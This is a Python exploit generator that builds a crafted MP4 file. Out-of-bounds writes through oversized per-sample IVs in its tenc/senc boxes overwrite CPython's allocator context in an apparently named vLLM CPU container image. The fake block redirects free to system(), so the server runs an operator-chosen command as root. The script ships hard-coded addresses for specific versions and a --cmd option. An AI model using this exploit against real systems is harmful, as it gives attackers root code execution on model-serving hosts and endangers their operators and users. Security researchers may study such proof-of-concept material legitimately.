#!/usr/bin/env python3
"""Build the vLLM MOV tenc/senc payload MP4 with an arbitrary command.

The 4-sample `senc` stages the two fixed-address landings and plants the fake
allocator block at A0 = _PyRuntime.mem.ctx; `obj.free` is set to system@plt, so
any Python object deallocation after the write runs `system(<command>)`.

Defaults target vllm/vllm-openai-cpu:v0.36.0 (CPython 3.14.11, amd64).

Usage:
  python3 build.py --cmd 'id>/tmp/pwned_s2' --out drain.mp4
  python3 build.py --cmd 'touch /tmp/pwned' --out /tmp/p.mp4

Options:
  --cmd TEXT     command executed as root on the target (default: id>/tmp/pwned_s2)
  --out PATH     output file (default: drain.mp4)
  --drain N      benign class-64 drain samples (default: 2000)
  --x1 ADDR      fixed writable .data slot holding W1 (default: 0xd5d760)
  --w1 ADDR      fixed .bss landing for the first staged write (default: 0xde95b0)
  --a0 ADDR      _PyRuntime.mem.ctx (default: 0xd99228)

The defaults are constants of the vllm/vllm-openai-cpu:v0.36.0 amd64 image
(static, non-PIE CPython 3.14.11); for v0.35.0 (CPython 3.14.10) use
--x1 0x13c2980 --w1 0x1476ed0 --a0 0x1429d48 with the 3.14.10 allocator
addresses from git history, or run offsets.py against the image.
"""
import argparse
import struct

A0_DEFAULT = 0xd99228           # _PyRuntime.mem.ctx (CPython 3.14.11 / vLLM 0.36.0)
X1_DEFAULT = 0xd5d760           # writable .data slot whose qword is W1 (_PyExc_NameError)
W1_DEFAULT = 0xde95b0           # .bss landing (qword 0) (NameError_methods)
CMD_OFF = 0x50                  # command offset inside the fake block
IVLEN = 255                     # per_sample_iv_size = OOB write length
DRAIN_IV = 16

# fixed image constants used by the fake allocator block
MEM_MALLOC = 0x1201ec0
MEM_CALLOC = 0x125db00
MEM_REALLOC = 0x122a200
MEM_FREE = 0x1201bc0
SYSTEM_PLT = 0xcd6b80


def box(t, p=b''):
    return struct.pack('>I', 8 + len(p)) + t + p


def fullbox(t, ver, flags, p=b''):
    return box(t, struct.pack('>B', ver) + flags.to_bytes(3, 'big') + p)


def mvhd():
    p = struct.pack('>IIII', 0, 0, 1000, 1000)
    p += struct.pack('>I', 0x00010000) + struct.pack('>H', 0x0100) + b'\0\0' + b'\0' * 8
    p += struct.pack('>9i', 0x10000, 0, 0, 0, 0x10000, 0, 0, 0, 0x40000000) + b'\0' * 24 + struct.pack('>I', 2)
    return fullbox(b'mvhd', 0, 0, p)


def tkhd(tid=1):
    p = struct.pack('>IIII', 0, 0, tid, 0) + struct.pack('>I', 1000)
    p += b'\0' * 8 + struct.pack('>hhhh', 0, 0, 0, 0)
    p += struct.pack('>9i', 0x10000, 0, 0, 0, 0x10000, 0, 0, 0, 0x40000000) + struct.pack('>II', 0, 0)
    return fullbox(b'tkhd', 0, 3, p)


def mdhd():
    return fullbox(b'mdhd', 0, 0, struct.pack('>IIII', 0, 0, 1000, 1000) + struct.pack('>HH', 0x55c4, 0))


def hdlr(ht=b'vide'):
    return fullbox(b'hdlr', 0, 0, struct.pack('>I', 0) + ht + b'\0' * 12 + b'V\0')


def dinf():
    return box(b'dinf', fullbox(b'dref', 0, 0, struct.pack('>I', 1) + fullbox(b'url ', 0, 1)))


def stbl():
    avcC = box(b'avcC', bytes([1, 0x64, 0, 0x1f, 0xff, 0xe1, 0, 2, 0x67, 0x64]))
    entry = struct.pack('>I', 0) + b'avc1' + b'\0' * 6 + struct.pack('>H', 1)
    entry += struct.pack('>HH', 0, 0) + b'\0' * 12
    entry += struct.pack('>HH', 16, 16) + struct.pack('>II', 0x480000, 0x480000)
    entry += b'\0' * 4 + struct.pack('>H', 1) + b'\0' * 32 + struct.pack('>Hh', 24, -1)
    entry += avcC
    entry = struct.pack('>I', len(entry)) + entry[4:]
    stsd = fullbox(b'stsd', 0, 0, struct.pack('>I', 1) + entry)
    stts = fullbox(b'stts', 0, 0, struct.pack('>I', 0))
    stsc = fullbox(b'stsc', 0, 0, struct.pack('>I', 0))
    stsz = fullbox(b'stsz', 0, 0, struct.pack('>II', 0, 0))
    stco = fullbox(b'stco', 0, 0, struct.pack('>I', 0))
    return box(b'stbl', stsd + stts + stsc + stsz + stco)


def moov():
    minf = box(b'minf', fullbox(b'vmhd', 0, 1, struct.pack('>HHHH', 0, 0, 0, 0)) + dinf() + stbl())
    mdia = box(b'mdia', mdhd() + hdlr() + minf)
    trak = box(b'trak', tkhd() + mdia)
    trex = fullbox(b'trex', 0, 0, struct.pack('>IIIII', 1, 1, 1000, 16, 0))
    return box(b'moov', mvhd() + trak + box(b'mvex', trex))


def tenc(ivlen, key=b'\x11' * 16):
    return fullbox(b'tenc', 0, 0, bytes([0, 0, 1, ivlen]) + key)


def senc(payloads, flags=0):
    p = struct.pack('>I', len(payloads))
    for pl in payloads:
        p += pl
        if flags & 2:
            p += struct.pack('>H', 0)
    return fullbox(b'senc', 0, flags, p)


def tfhd():
    return fullbox(b'tfhd', 0, 0x020000, struct.pack('>I', 1))


def moof(seq, children):
    return box(b'moof', fullbox(b'mfhd', 0, 0, struct.pack('>I', seq)) + box(b'traf', tfhd() + children))


def sidx(sizes, timescale=1000):
    p = struct.pack('>III', 1, timescale, 0) + struct.pack('>I', 0)
    p += struct.pack('>HH', 0, len(sizes))
    for s in sizes:
        p += struct.pack('>III', s, 1000, 0)
    return fullbox(b'sidx', 0, 0, p)


def le64(v):
    return struct.pack('<Q', v)


def payloads(cmd, x1, w1, a0):
    """The 4 per-sample IV payloads (255 B each)."""
    if len(cmd) > IVLEN - CMD_OFF - 1:
        raise SystemExit("command too long: %d > %d" % (len(cmd), IVLEN - CMD_OFF - 1))

    p0 = b'\x00' * 128 + le64(x1) + b'\x00' * (IVLEN - 136)      # link L128 = X1
    p1 = le64(a0) + b'\x00' * (IVLEN - 8)                          # 255 B write at W1, fabricate *(W1)=A0
    p2 = b'\x00' * 128 + le64(w1) + b'\x00' * (IVLEN - 136)       # link L128 = W1
    blk = bytearray(IVLEN)
    for off, val in ((0x08, MEM_MALLOC), (0x10, MEM_CALLOC), (0x18, MEM_REALLOC),
                     (0x20, MEM_FREE), (0x28, a0 + CMD_OFF), (0x30, MEM_MALLOC),
                     (0x38, MEM_CALLOC), (0x40, MEM_REALLOC), (0x48, SYSTEM_PLT)):
        blk[off:off + 8] = le64(val)
    blk[CMD_OFF:CMD_OFF + len(cmd)] = cmd.encode()
    blk[CMD_OFF + len(cmd)] = 0
    p3 = bytes(blk)
    return [p0, p1, p2, p3]


def build(cmd, drain, x1, w1, a0):
    ps = payloads(cmd, x1, w1, a0)
    ft = box(b'ftyp', b'isom' + struct.pack('>I', 0x200) + b'isomiso2avc1mp41')
    mv = moov()
    mdat0 = box(b'mdat', b'\0')

    drain_senc = senc([b'\x33' * DRAIN_IV] * drain, 0)
    f1 = moof(1, tenc(DRAIN_IV) + drain_senc)
    md1 = box(b'mdat', b'\x00' * 16)
    f2 = moof(2, tenc(IVLEN, key=b'\x22' * 16))
    md2 = box(b'mdat', b'\x00' * 16)
    f3 = moof(3, senc(ps, 0))
    md3 = box(b'mdat', b'\xAA' * 32)

    tail = f1 + md1 + f2 + md2 + f3 + md3
    sx = sidx([len(f1) + len(md1), len(f2) + len(md2), len(f3) + len(md3)])
    return ft + mv + mdat0 + sx + tail


def main():
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument('--cmd', default='id>/tmp/pwned_s2',
                    help='command run as root (max %d bytes)' % (IVLEN - CMD_OFF - 1))
    ap.add_argument('--out', default='drain.mp4')
    ap.add_argument('--drain', type=int, default=2000)
    ap.add_argument('--x1', type=lambda s: int(s, 0), default=X1_DEFAULT)
    ap.add_argument('--w1', type=lambda s: int(s, 0), default=W1_DEFAULT)
    ap.add_argument('--a0', type=lambda s: int(s, 0), default=A0_DEFAULT)
    a = ap.parse_args()
    data = build(a.cmd, a.drain, a.x1, a.w1, a.a0)
    with open(a.out, 'wb') as f:
        f.write(data)
    print('wrote %s len %d cmd %r drain %d x1=%#x w1=%#x a0=%#x'
          % (a.out, len(data), a.cmd, a.drain, a.x1, a.w1, a.a0))


if __name__ == '__main__':
    main()
